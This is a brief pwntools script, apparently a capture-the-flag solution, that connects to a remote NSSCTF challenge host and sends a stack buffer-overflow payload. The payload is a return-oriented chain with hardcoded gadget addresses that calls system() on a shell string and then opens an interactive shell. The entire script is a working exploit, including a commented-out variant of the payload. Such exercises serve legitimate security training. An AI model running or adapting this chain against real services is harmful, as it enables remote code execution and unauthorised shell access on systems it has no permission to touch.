from pwn import *
p = remote('node4.anna.nssctf.cn', '23508')

_pop_rdi = 0x4005e3
_ret = 0x400416
_bin = 0x400540
_system = 0x400430
# 0x = 16, 16 + 8 = 24
# payload = flat(b'a' * 24, p64(_pop_rdi), p64(_ret), p64(_bin + 1), p64(_system))
payload = flat(b'a' * (0x10 + 8), p64(_ret), p64(_pop_rdi), p64(_bin + 1), p64(_system))
p.sendline(payload)
p.interactive()